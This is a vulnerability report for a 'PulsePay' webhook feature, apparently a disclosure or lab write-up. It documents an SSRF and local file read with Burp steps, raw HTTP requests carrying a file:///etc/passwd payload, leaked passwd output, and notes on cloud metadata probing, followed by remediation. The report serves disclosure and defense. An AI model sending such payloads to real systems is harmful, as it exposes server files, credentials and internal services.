## Title
PulsePay - Server-Side Request Forgery (SSRF) and Local File Read via Webhook Endpoint URL

## Description
**Affected URL:** https://viewer.pwnedbox.site/

A Server-Side Request Forgery (SSRF) vulnerability exists in the **Send Test Event** feature of the Webhooks panel on `viewer.pwnedbox.site`. When a user submits a `POST /` request with `test_webhook=1`, the backend uses cURL to fetch the user-supplied `webhook_url` parameter and renders the full response body inside the **Recent Delivery Attempts** preview panel. Because the application fails to restrict URI schemes (such as `file://`) or validate that the target resolves to an external public IP address, an attacker can supply `file:///etc/passwd` to read arbitrary local files from the server filesystem.

## Steps to Reproduce
1. Log in to `https://viewer.pwnedbox.site/` and navigate to the **Webhooks** section.
2. Under **Send Test Event**, enter any value (e.g., `test`) into the **Webhook Endpoint URL** field, click **Send Test Event**, and intercept the `POST /` request in a proxy tool (e.g., Burp Suite).
3. Send the captured request to Burp Repeater and modify the `webhook_url` parameter in the request body from `test` to `file:///etc/passwd` (`webhook_url=file:///etc/passwd&event_type=payment.received&test_webhook=1`).
4. Send the modified request and inspect the HTTP response body (or switch to the **Render** tab) to view the contents of `/etc/passwd` displayed under **Recent Delivery Attempts**.

## POC (Proof of Concept)
**Target Endpoint:** `https://viewer.pwnedbox.site/`

**Original HTTP Request:**
```http
POST / HTTP/2
Host: viewer.pwnedbox.site
Cookie: PHPSESSID=38ala8abfbd2ce4b08b0d49c7cf44f64
Content-Type: application/x-www-form-urlencoded
Content-Length: 59

webhook_url=test&event_type=payment.received&test_webhook=1
```

**Manipulated HTTP Request:**
```http
POST / HTTP/2
Host: viewer.pwnedbox.site
Cookie: PHPSESSID=38ala8abfbd2ce4b08b0d49c7cf44f64
Content-Type: application/x-www-form-urlencoded
Content-Length: 73

webhook_url=file:///etc/passwd&event_type=payment.received&test_webhook=1
```

**HTTP Response Snippet:**
```html
<div class="response-preview">
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
...
</div>
```

**Visual Evidence:**
- PulsePay Webhooks interface (`viewer.pwnedbox.site`) showing the **Send Test Event** form and Burp Suite capturing `POST /` with `webhook_url=test`.
  <img width="1916" height="981" alt="image" src="https://github.com/user-attachments/assets/c27bbf87-bc2e-4540-84a6-b7f93721dff9" /><br><br>

- Burp Repeater request sending `webhook_url=file:///etc/passwd` and returning the full contents of `/etc/passwd` inside `<div class="response-preview">`.
  <img width="1577" height="891" alt="image" src="https://github.com/user-attachments/assets/382a1cb0-e56d-419e-a8ff-ed4d3a0087fe" /><br><br>

- Rendered HTML response confirming `/etc/passwd` output displayed under **Recent Delivery Attempts**.
  <img width="921" height="745" alt="image" src="https://github.com/user-attachments/assets/1b92f077-9171-461a-8b22-b7ac09f20a2e" /><br>

## Impact
Because the server processes arbitrary URI schemes and renders raw response contents back to the user:
- **Arbitrary Local File Disclosure:** Attackers can use the `file://` protocol to read sensitive server files, including `/etc/passwd`, application source code, database credentials, and environment configuration files (`.env`).
- **Internal Network & Metadata Exploitation:** Attackers can probe internal services (such as `https://myserver.internal:8080/events` visible in the endpoint list), scan internal ports, and query cloud metadata endpoints (`http://169.254.169.254/`).

## Remediation
1. **Restrict Allowed URI Schemes:** Configure cURL (`CURLOPT_PROTOCOLS` and `CURLOPT_REDIR_PROTOCOLS`) to strictly allow only `http://` and `https://`, explicitly disabling `file://`, `gopher://`, `dict://`, and other dangerous schemes.
2. **Block Private & Internal IP Ranges:** Resolve the target hostname via DNS prior to making the outbound request and reject any IP address falling within loopback (`127.0.0.0/8`), link-local (`169.254.0.0/16`), or private RFC 1918 ranges (`10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`), and disable automatic HTTP redirects (`CURLOPT_FOLLOWLOCATION = false`).
3. **Avoid Returning Full Response Bodies:** Return only the HTTP status code and delivery latency in the webhook test UI rather than rendering raw response contents.
